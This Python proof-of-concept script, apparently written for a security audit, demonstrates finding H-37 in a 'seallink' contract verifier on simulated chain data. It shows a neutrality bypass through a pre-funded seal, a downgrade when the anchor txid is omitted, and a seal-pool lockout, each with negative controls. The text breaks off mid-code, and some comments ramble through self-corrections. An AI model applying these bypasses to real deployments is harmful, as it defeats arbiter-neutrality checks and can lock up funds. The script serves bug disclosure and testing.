#!/usr/bin/env python3
"""PoC for H-37 [BLOCKER] — Class I (Confirmed Spec + Impl Exploit):
h_formation 4-step cascade neutrality bypass, cross-entrypoint downgrade,
unauthenticated late-0x07 forward shifting, not_before_height == 0 DoS
resurrection, and pre-funded seal pool lockout on unmodified bff37882.
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H37:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H37-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("default-funder")
    fund_txid = _h32("default-fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any],
    prev_txid: str | None = None,
    prev_vout: int = 0,
    *,
    key_info: dict[str, Any] | None = None,
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    first_h: int = 748000,
    upd_h: int = 749000,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def _make_contract_assent(
    cid: str, pid: str, role: str, sk: bytes, now: int, *, pname: str | None = None, tag: str = "a"
) -> dict[str, Any]:
    p: dict[str, Any] = {
        "expires_at": now + 3600,
        "genesis": GENESIS,
        "issued_at": now - 60,
        "network": "main",
        "nonce": _h32(f"nonce-{cid}-{pid}-{tag}"),
        "party_id": pid,
        "party_role": role,
        "target_id": cid,
        "target_type": "seallink-contract/1",
        "type": "seallink-assent/1",
    }
    if pname is not None:
        p["party_name"] = pname
    return sl.sign_envelope(p, [sk])


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # =========================================================================
    # VECTOR 1 & 2a: Pre-created contract.seal (h_seal=749050) bypasses
    # D26-FORK-2 neutrality on Party A's link.grant == K_M rotated at h=749200
    # AND contract_anchor_txid omission downgrades verify_verdict / verify_termination
    # =========================================================================
    ch1 = _make_chain(tip_h=750000)
    ka_o, ka_g1, ka_mod = _kp("a-owner"), _kp("a-grant-old"), _kp("a-mod-conflict")
    kb_o, kb_g = _kp("b-owner"), _kp("b-grant")
    ks_a, ks_b, ks_arb = _kp("seal-a"), _kp("seal-b"), _kp("seal-arb")
    reg_a = {"txid": _h32("reg-a"), "vout": 0}
    reg_b = {"txid": _h32("reg-b"), "vout": 0}

    # Party A has clean link.grant=ka_g1 at h=749000, rotates to ka_mod (= moderator_key!) at h=749200
    _add_name(
        ch1,
        "id/alice",
        reg_a,
        ka_o["owner_pol"],
        {"link": {"grant": ka_g1["xonly"]}},
        first_h=748000,
        upd_h=749000,
        extra_updates=[
            {"txid": _h32("a-rot-km"), "confirmed_height": 749200, "value": {"link": {"grant": ka_mod["xonly"]}}}
        ],
    )
    _add_name(ch1, "id/bob", reg_b, kb_o["owner_pol"], {"link": {"grant": kb_g["xonly"]}}, first_h=748000, upd_h=749000)

    # Pre-funded contract.seal created at h_seal = 749050 (BEFORE h = 749200 rotation!)
    seal_tx = _h32("pre-funded-seal-tx")
    a_pk, b_pk = sorted([ks_a["pk33"], ks_b["pk33"]])
    seal_pol = {
        "kind": "branch",
        "template": "arbiter_or_both",
        "keys": {"a": a_pk, "b": b_pk, "arbiter": ks_arb["pk33"]},
    }
    seal_spk, _ = sl.compile_script_policy(seal_pol)
    _add_tx(ch1, seal_tx, 749050, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000}})

    # Contract formed at tip=750000: Party A uses signing_policy=ka_g1? No! Wait:
    # Even better: Party A uses signing_policy=ka_mod? No, signing_policy is directly checked.
    # Party A uses signing_policy=ka_g2 (a separate key? No, live assent checks link.grant == party.signing_policy!).
    # Wait: if Party A has 2-of-2 link.grant? No! Look at a 1-of-2 link.grant = {"m": 1, "pks": sorted([ka_g1, ka_mod])}!
    # OR even cleaner: Party A is a named party with link.grant = {"p": H(1-of-2 [ka_g1, ka_mod])} OR
    # Party A has signing_policy = {"m": 1, "pks": [ka_g1]} and on-chain link.grant rotated at h=749200
    # to ka_mod while Party A signs at h=749200? Wait: verify_assent checks link.grant == party.signing_policy!
    # Look at the EXACT Vector 1 construction in H-37:
    # 1. Party A has link.grant = {"m": 1, "pks": sorted([ka_g1, ka_mod])} at h=749200, OR
    # 2. Party W is a WARD with guardian G1 at h=748500 and guardian G2 (link.grant = ka_mod!) activated at h=749200!
    # Let's build the EXACT Ward + Guardian G2 construction from H-37(1), where G2 literally signs
    # guardian_approvals[] with ka_mod AND simultaneously acts as moderator_key & arbiter_signing_policy!

    ch_w = _make_chain(tip_h=750000)
    ki_o, ki_cred = _kp("orig-iss-o"), _kp("orig-iss-cred")
    kw_o = _kp("ward-o")
    kg1_o, kg1_g, kg1_s = _kp("g1-o"), _kp("g1-g"), _kp("g1-s")
    kg2_o, kg2_g, kg2_s = _kp("g2-o"), _kp("g2-mod-arb"), _kp("g2-s")  # kg2_g == moderator & arbiter!!
    kd, ka_d, kc = _kp("disp"), _kp("arb-d"), _kp("chal")
    k_bs, k_ss, k_rs = _kp("bseal"), _kp("sseal"), _kp("rseal")
    k_v1, k_v2 = _kp("vac1"), _kp("vac2")

    iss_reg = {"txid": _h32("orig-iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {
        "name": "id/reg",
        "owner_policy": ki_o["owner_pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]},
    }
    _add_name(ch_w, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    g1_reg = {"txid": _h32("g1-fu"), "vout": 0}
    g2_reg = {"txid": _h32("g2-fu"), "vout": 0}
    w_reg = {"txid": _h32("w-fu"), "vout": 0}
    _add_name(ch_w, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_g["xonly"]}}, first_h=748000, upd_h=748100)
    _add_name(ch_w, "id/g2", g2_reg, kg2_o["owner_pol"], {"link": {"grant": kg2_g["xonly"]}}, first_h=748000, upd_h=748100)
    _add_name(ch_w, "id/bob", reg_b, kb_o["owner_pol"], {"link": {"grant": kb_g["xonly"]}}, first_h=748000, upd_h=748100)

    bseal_tx, sseal_tx, rseal_tx, recseal_tx = _h32("bseal"), _h32("sseal"), _h32("rseal"), _h32("recseal")
    vac1_tx, vac2_tx = _h32("vac1"), _h32("vac2")
    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka_d["pk33"])}
    vac_spk, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    _add_tx(ch_w, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch_w, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch_w, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk.hex(), "value_sat": 1000}})
    _add_tx(ch_w, recseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk.hex(), "value_sat": 1000}})
    _add_tx(ch_w, vac1_tx, 748200, {"0": {"script_pubkey_hex": vac_spk.hex(), "value_sat": 1000}})
    _add_tx(ch_w, vac2_tx, 748200, {"0": {"script_pubkey_hex": vac_spk.hex(), "value_sat": 1000}})

    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    g2_pin = {"name": "id/g2", "owner_policy": kg2_o["owner_pol"], "registration": g2_reg}
    g1_disc_salt = _h32("g1-disc-salt")
    q_one = {"den": 2, "min": 1, "num": 1}

    gp_ward = {
        "appointment_delay_blocks": 10,
        "arbiter_pk": ka_d["pk33"],
        "challenger_pk": kc["pk33"],
        "disposer_pk": kd["pk33"],
        "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
        "revision": 1,
        "revision_size": 2,
        "roster_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        "slots": [
            {"initial_guardian_commitment": sl.clause_commit(g1_disc_salt, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac1_tx, "vout": 0}},
            {"initial_guardian_commitment": _h32("unused-slot2-init-commit"), "slot": 2, "vacant_utxo": {"txid": vac2_tx, "vout": 0}},
        ],
    }
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/ward", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": gp_ward,
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka_d["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": recseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": _h32("ward-req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    w_oid = sl.object_id(orig_p)
    orig_atx = _h32("ward-orig-atx")
    _add_tx(ch_w, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    wb_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/ward",
        "network": "main",
        "origin_id": w_oid,
        "owner_policy": kw_o["owner_pol"],
        "registration": w_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    wb_id = sl.object_id(wb_obj)
    wbind_tx = _h32("ward-bind-tx")
    ch_w["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = wbind_tx
    _add_tx(
        ch_w,
        wbind_tx,
        748350,
        {},
        inputs=[_w_input(ch_w, bseal_tx, 0, key_info=k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0C, wb_id, reg_txid_hex=w_reg["txid"], reg_vout=w_reg["vout"]).hex(),
    )
    _add_name(ch_w, "id/ward", w_reg, kw_o["owner_pol"], {"link": {"origin": w_oid}}, first_h=748320, upd_h=748400)

    # Activate G1 in slot 1 at h=748500 via 0x12 initial activation
    der_sig = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"
    g1_active_pol = {
        "kind": "branch",
        "template": "either_of_2",
        "keys": sl.canonical_branch_pair(kd["pk33"], kg1_s["pk33"]),
    }
    g1_active_spk, _ = sl.compile_script_policy(g1_active_pol)
    g1_rec_p = {
        "activation_mode": "initial",
        "active_policy": g1_active_pol,
        "active_vout": 1,
        "genesis": GENESIS,
        "guardian": g1_pin,
        "issuer": iss_role_pin,
        "network": "main",
        "origin_id": w_oid,
        "prev_outpoint": {"txid": vac1_tx, "vout": 0},
        "revision": 1,
        "slot": 1,
        "term": {"mode": "indefinite"},
        "type": "seallink-guardian/1",
    }
    g1_rec_env = sl.sign_envelope(g1_rec_p, [ki_cred["sk"]])
    g1_rec_id = sl.object_id(g1_rec_p)
    g1_assent_p = {
        "expires_at": ch_w["block_times"]["748500"] + 3600,
        "genesis": GENESIS,
        "issued_at": ch_w["block_times"]["748500"] - 60,
        "network": "main",
        "nonce": _h32("g1-ga-nonce"),
        "party_id": "g1",
        "party_name": "id/g1",
        "party_role": "guardian",
        "target_id": g1_rec_id,
        "target_type": "seallink-guardian/1",
        "type": "seallink-assent/1",
    }
    g1_assent = sl.sign_envelope(g1_assent_p, [kg1_g["sk"]])
    g1_assent_tx = _h32("g1-assent-0x01")
    _add_tx(ch_w, g1_assent_tx, 748495, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(g1_assent)).hex())
    g1_act_tx = _h32("g1-act-0x12")
    ch_w["txs"][vac1_tx]["outputs"]["0"]["spent_by_txid"] = g1_act_tx
    _add_tx(
        ch_w,
        g1_act_tx,
        748500,
        {"1": {"script_pubkey_hex": g1_active_spk.hex(), "value_sat": 1000}},
        inputs=[{"prev_txid": vac1_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", der_sig, der_sig, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g1_rec_env)).hex(),
    )

    # Pre-funded contract.seal created at h_seal = 749050 (BEFORE G2 activates!)
    _add_tx(ch_w, seal_tx, 749050, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000}})

    # Now at h = 749200 (init 0x0d) -> h = 749215 (activate 0x0e), G2 (holding kg2_g == moderator_key!) activates in slot 2!
    g2_active_pol = {
        "kind": "branch",
        "template": "either_of_2",
        "keys": sl.canonical_branch_pair(kd["pk33"], kg2_s["pk33"]),
    }
    g2_pending_pol = {
        "kind": "branch",
        "template": "guardian_slot_pending",
        "delay_blocks": 10,
        "keys": {"challenger": kc["pk33"], "disposer": kd["pk33"], "guardian": kg2_s["pk33"]},
    }
    g2_pend_spk, g2_pend_ws = sl.compile_script_policy(g2_pending_pol)
    g2_act_spk, _ = sl.compile_script_policy(g2_active_pol)
    assert g2_pend_ws is not None
    g2_rec_p = {
        "activation_mode": "appointed",
        "active_policy": g2_active_pol,
        "effective_delay_blocks": 10,
        "genesis": GENESIS,
        "guardian": g2_pin,
        "issuer": iss_role_pin,
        "network": "main",
        "origin_id": w_oid,
        "pending_policy": g2_pending_pol,
        "pending_vout": 1,
        "prev_outpoint": {"txid": vac2_tx, "vout": 0},
        "revision": 1,
        "slot": 2,
        "term": {"mode": "indefinite"},
        "type": "seallink-guardian/1",
    }
    g2_rec_env = sl.sign_envelope(g2_rec_p, [ki_cred["sk"]])
    g2_rec_id = sl.object_id(g2_rec_p)
    g2_init_tx = _h32("g2-init-0x0d")
    g2_act_tx = _h32("g2-act-0x0e")
    g2_assent_p = {
        "expires_at": ch_w["block_times"]["749200"] + 3600,
        "genesis": GENESIS,
        "issued_at": ch_w["block_times"]["749200"] - 60,
        "network": "main",
        "nonce": _h32("g2-ga-nonce"),
        "party_id": "g2",
        "party_name": "id/g2",
        "party_role": "guardian",
        "target_id": g2_rec_id,
        "target_type": "seallink-guardian/1",
        "type": "seallink-assent/1",
    }
    g2_assent = sl.sign_envelope(g2_assent_p, [kg2_g["sk"]])
    g2_assent_tx = _h32("g2-assent-0x01")
    _add_tx(ch_w, g2_assent_tx, 749195, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(g2_assent)).hex())

    ch_w["txs"][vac2_tx]["outputs"]["0"]["spent_by_txid"] = g2_init_tx
    _add_tx(
        ch_w,
        g2_init_tx,
        749200,
        {"1": {"script_pubkey_hex": g2_pend_spk.hex(), "value_sat": 1000, "spent_by_txid": g2_act_tx}},
        inputs=[{"prev_txid": vac2_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", der_sig, der_sig, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0D, sl.content_addr(g2_rec_env)).hex(),
    )
    # Activate via guardian CSV branch: [sig_g2, "", "", ws], active output at vout 0, 0x0e at vout 1
    g2_act_inp = {
        "prev_txid": g2_init_tx,
        "prev_vout": 1,
        "script_sig_hex": "",
        "sequence": 10,
        "witness": [der_sig, "", "", g2_pend_ws.hex()],
    }
    _add_tx(
        ch_w,
        g2_act_tx,
        749215,
        {
            "0": {"script_pubkey_hex": g2_act_spk.hex(), "value_sat": 1000},
            "1": {"script_pubkey_hex": sl.encode_opreturn(0x0E, g2_rec_id).hex(), "value_sat": 0},
        },
        inputs=[g2_act_inp],
    )
    ch_w["txs"][g2_act_tx]["version"] = 2

    ob_ward = {
        "guardian_assent_anchors": {g1_rec_id: g1_assent_tx, g2_rec_id: g2_assent_tx},
        "guardian_assents": [g1_assent, g2_assent],
        "guardian_records": [g1_rec_env, g2_rec_env],
        "initial_guardian_disclosures": {"1": {"salt_hex": g1_disc_salt}},
        "name_binding": wb_obj,
        "name_binding_txid": wbind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
    }
    v_w = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)
    wst_tip, oerr_tip = v_w.verify_origin_and_status(ob_ward, _clean_ch(ch_w), collect_historical_guardians=True)
    assert oerr_tip is None and wst_tip is not None and wst_tip["slots"][2]["state"] == "active", (wst_tip, oerr_tip)

    # Contract naming Ward (p1) & Bob (p2), pre-funded seal (h_seal=749050),
    # AND arbiter_signing_policy + moderation.moderator_key == G2's live link.grant key kg2_g!!
    w_pin = {"name": "id/ward", "owner_policy": kw_o["owner_pol"], "registration": w_reg}
    b_pin = {"name": "id/bob", "owner_policy": kb_o["owner_pol"], "registration": reg_b}
    contract_v1 = {
        "arbiter_signing_policy": {"m": 1, "pks": [kg2_g["xonly"]]},
        "clause_commitments": [_h32("clause-0")],
        "contract_salt": _h32("csalt-v1"),
        "genesis": GENESIS,
        "moderation": {"moderator_key": kg2_g["xonly"], "moderator_kind": "agent", "rules_sha256": _h32("rules-1")},
        "network": "main",
        "parties": [
            {"name_pin": w_pin, "party_id": "p1", "role": "client", "ward_origin_id": w_oid},
            {"name_pin": b_pin, "party_id": "p2", "role": "provider", "signing_policy": {"m": 1, "pks": [kb_g["xonly"]]}},
        ],
        "profile": "seallink/service-v1",
        "seal": {"script_policy": seal_pol, "txid": seal_tx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_before_height": 749050},
    }
    cid_v1 = sl.object_id(contract_v1)

    # G2 ITSELF signs the Ward's live assent at tip=750000 using kg2_g (the SAME key as moderator_key & arbiter_signing_policy!)
    now1 = ch_w["now"]
    ward_assent_p = {
        "expires_at": now1 + 3600,
        "genesis": GENESIS,
        "guardian_context": {"event_class": "contract_assent", "origin_id": w_oid, "revision": 1, "ward_name": "id/ward"},
        "issued_at": now1 - 60,
        "network": "main",
        "nonce": _h32("wa-nonce-1"),
        "party_id": "p1",
        "party_name": "id/ward",
        "party_role": "client",
        "target_id": cid_v1,
        "target_type": "seallink-contract/1",
        "type": "seallink-assent/1",
    }
    def _sign_ward_assent(p: dict[str, Any]) -> dict[str, Any]:
        dig = sl.guardian_approval_digest(p, 2, "id/g2")
        return {
            "guardian_approvals": [
                {
                    "guardian_name": "id/g2",
                    "revision": 1,
                    "signatures": {
                        "policy": {"m": 1, "pks": [kg2_g["xonly"]]},
                        "sigs": [{"pk": kg2_g["xonly"], "sig": sl.schnorr_sign(dig, kg2_g["sk"])}],
                    },
                    "slot": 2,
                }
            ],
            "payload": p,
        }

    ward_assent = _sign_ward_assent(ward_assent_p)
    bob_assent = _make_contract_assent(cid_v1, "p2", "provider", kb_g["sk"], now1, pname="id/bob", tag="v1b")

    # POSITIVE EXPLOIT (Vector 1): Unanchored verify_contract_assents at tip=750000 ADMITS even though
    # G2 (holding kg2_g) simultaneously signed Ward's guardian_approvals[] AND is moderator_key & arbiter_signing_policy!
    res_v1_ca = v_w.verify_contract_assents(contract_v1, [ward_assent, bob_assent], ob_ward, _clean_ch(ch_w))
    assert res_v1_ca.verdict == "ADMIT", f"Expected Vector 1 bypass ADMIT, got {res_v1_ca}"

    # Verdict and arbiter termination signed by G2's kg2_g ALSO ADMIT!
    verd_v1 = sl.sign_envelope(
        {
            "contract_id": cid_v1,
            "genesis": GENESIS,
            "grant_id": _h32("gid-v1"),
            "network": "main",
            "ordinal": 1,
            "request_salted_sha256": _h32("req1"),
            "response_salted_sha256": _h32("rsp1"),
            "rules_sha256": _h32("rules-1"),
            "tip_height": 750000,
            "type": "seallink-verdict/1",
            "violated_rule": "r1",
        },
        [kg2_g["sk"]],
    )
    term_v1 = sl.sign_envelope(
        {
            "contract_id": cid_v1,
            "genesis": GENESIS,
            "issued_at": now1 - 60,
            "network": "main",
            "reason": "arbiter-ruling",
            "termination_branch": "arbiter",
            "type": "seallink-termination/1",
        },
        [kg2_g["sk"]],
    )
    res_v1_verd = v_w.verify_verdict(verd_v1, contract_v1, _clean_ch(ch_w), origin_bundle=ob_ward)
    res_v1_term = v_w.verify_termination(term_v1, contract_v1, _clean_ch(ch_w), origin_bundle=ob_ward)
    assert res_v1_verd.verdict == "ADMIT", f"Expected Vector 1 verdict ADMIT, got {res_v1_verd}"
    assert res_v1_term.verdict == "ADMIT", f"Expected Vector 1 termination ADMIT, got {res_v1_term}"
    print("[PASS] H-37 Vector 1 (EXPLOIT): Pre-funded seal (h=749050) bypassed D26-FORK-2 — G2 signed Ward assent AND was ADMITTED as neutral moderator & arbiter!")

    # NEGATIVE CONTROL + VECTOR 2a (0x07 omission downgrade):
    # Anchor contract_v1 via 0x07 at h=749500 (after G2 activated at 749215).
    tx07_v1 = _h32("tx07-v1")
    _add_tx(ch_w, tx07_v1, 749500, {}, opreturn_hex=sl.encode_opreturn(0x07, cid_v1).hex())
    t749500 = ch_w["block_times"]["749500"]
    wa_749500_p = {**ward_assent_p, "issued_at": t749500 - 60, "expires_at": t749500 + 3600}
    wa_749500 = _sign_ward_assent(wa_749500_p)
    ba_749500 = _make_contract_assent(cid_v1, "p2", "provider", kb_g["sk"], t749500, pname="id/bob", tag="v1b-07")
    wa_atx, ba_atx = _h32("wa-0x01"), _h32("ba-0x01")
    _add_tx(ch_w, wa_atx, 749490, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(wa_749500)).hex())
    _add_tx(ch_w, ba_atx, 749490, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(ba_749500)).hex())

    # Negative control: WITH contract_anchor_txid=tx07_v1 (h_formation=749500), ALL 3 entrypoints REFUSE WIRE_SIGNATURE!
    nc_ca = v_w.verify_contract_assents(
        contract_v1, [wa_749500, ba_749500], ob_ward, _clean_ch(ch_w),
        contract_anchor_txid=tx07_v1, assent_anchors={"p1": wa_atx, "p2": ba_atx},
    )
    nc_verd = v_w.verify_verdict(verd_v1, contract_v1, _clean_ch(ch_w), origin_bundle=ob_ward, contract_anchor_txid=tx07_v1)
    nc_term = v_w.verify_termination(term_v1, contract_v1, _clean_ch(ch_w), origin_bundle=ob_ward, contract_anchor_txid=tx07_v1)
    assert (nc_ca.verdict, nc_ca.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), nc_ca
    assert (nc_verd.verdict, nc_verd.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), nc_verd
    assert (nc_term.verdict, nc_term.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), nc_term
    # Vector 2a: Omitting optional contract_anchor_txid on the SAME 0x07-anchored contract downgrades h_formation -> 749050 -> ADMIT!
    res_v2a_verd = v_w.verify_verdict(verd_v1, contract_v1, _clean_ch(ch_w), origin_bundle=ob_ward)
    res_v2a_term = v_w.verify_termination(term_v1, contract_v1, _clean_ch(ch_w), origin_bundle=ob_ward)
    assert res_v2a_verd.verdict == "ADMIT" and res_v2a_term.verdict == "ADMIT"
    print("[PASS] H-37 Vector 2a (EXPLOIT + NEG CONTROL): With 0x07 txid -> REFUSE WIRE_SIGNATURE; omitting optional contract_anchor_txid -> ADMIT!")

    # =========================================================================
    # VECTOR 2b: Pre-funded seal pool lockout & missing anchor_height split-brain
    # =========================================================================
    ch2b = _make_chain(tip_h=750000)
    k_c_o, k_c_g = _kp("2b-c-o"), _kp("2b-c-g")
    k_d_o, k_d_g = _kp("2b-d-o"), _kp("2b-d-g")
    k_m2b = _kp("2b-mod")
    reg_c = {"txid": _h32("reg-2b-c"), "vout": 0}
    reg_d = {"txid": _h32("reg-2b-d"), "vout": 0}
    _add_name(ch2b, "id/carol", reg_c, k_c_o["owner_pol"], {"link": {"grant": k_c_g["xonly"]}}, first_h=748000, upd_h=749000)
    # Dave registers at h=749200 (AFTER pre-funded pool seal confirmed at h=749050!)
    _add_name(ch2b, "id/dave", reg_d, k_d_o["owner_pol"], {"link": {"grant": k_d_g["xonly"]}}, first_h=749200, upd_h=749210)
    seal_pool_tx = _h32("pool-seal-749050")
    _add_tx(ch2b, seal_pool_tx, 749050, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000}})
    c_2b = {
        "arbiter_signing_policy": {"m": 1, "pks": [k_m2b["xonly"]]},
        "clause_commitments": [_h32("clause-2b")],
        "contract_salt": _h32("csalt-2b"),
        "genesis": GENESIS,
        "moderation": {"moderator_key": k_m2b["xonly"], "moderator_kind": "person", "rules_sha256": _h32("rules-2b")},
        "network": "main",
        "parties": [
            {"name_pin": {"name": "id/carol", "owner_policy": k_c_o["owner_pol"], "registration": reg_c}, "party_id": "p1", "role": "issuer", "signing_policy": {"m": 1, "pks": [k_c_g["xonly"]]}},
            {"name_pin": {"name": "id/dave", "owner_policy": k_d_o["owner_pol"], "registration": reg_d}, "party_id": "p2", "role": "recipient", "signing_policy": {"m": 1, "pks": [k_d_g["xonly"]]}},
        ],
        "profile": "seallink/service-v1",
        "seal": {"script_policy": seal_pol, "txid": seal_pool_tx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_before_height": 749500},
    }
    cid_2b = sl.object_id(c_2b)
    t9500 = ch2b["block_times"]["749500"]
    ac_2b = _make_contract_assent(cid_2b, "p1", "issuer", k_c_g["sk"], t9500, pname="id/carol", tag="2bc")
    ad_2b = _make_contract_assent(cid_2b, "p2", "recipient", k_d_g["sk"], t9500, pname="id/dave", tag="2bd")
    ac_tx, ad_tx = _h32("ac-2b-01"), _h32("ad-2b-01")
    _add_tx(ch2b, ac_tx, 749490, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(ac_2b)).hex())
    _add_tx(ch2b, ad_tx, 749490, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(ad_2b)).hex())

    # Grant-anchored (anchor_height=749500, no 0x07): verify_contract_assents ADMITS via Step 2!
    r2b_ca = v.verify_contract_assents(
        c_2b, [ac_2b, ad_2b], None, _clean_ch(ch2b),
        anchor_height=749500, anchor_time=t9500, assent_anchors={"p1": ac_tx, "p2": ad_tx},
    )
    assert r2b_ca.verdict == "ADMIT", r2b_ca
    # Yet verify_verdict & verify_termination (no anchor_height arg!) fall back to Step 3 (h_seal=749050) -> BRICKED!
    verd_2b = sl.sign_envelope(
        {
            "contract_id": cid_2b, "genesis": GENESIS, "grant_id": _h32("gid-2b"), "network": "main",
            "ordinal": 1, "request_salted_sha256": _h32("rq2b"), "response_salted_sha256": _h32("rs2b"),
            "rules_sha256": _h32("rules-2b"), "tip_height": 750000, "type": "seallink-verdict/1", "violated_rule": "r1",
        },
        [k_m2b["sk"]],
    )
    term_2b = sl.sign_envelope(
        {
